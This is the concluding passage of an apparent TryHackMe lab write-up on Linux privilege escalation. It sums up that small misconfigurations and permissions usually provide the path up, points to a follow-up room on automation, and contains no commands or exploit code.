The common thread across all of these is the same: privilege escalation rarely comes from a single dramatic flaw; it comes from a small misconfiguration that hands you something you weren't supposed to have. Enumerate carefully, check the permissions on everything that runs as another user, and the path up almost always reveals itself.

Next, in the [Linux Privilege Escalation: Automation](https://tryhackme.com/room/linprivautomation) room, we will take a look at automating the enumeration process and running public exploits.

### Questions

Done with the basics!

> No answer needed

---

5:50 PM, 21/12/2026 * Thv0n9K1nG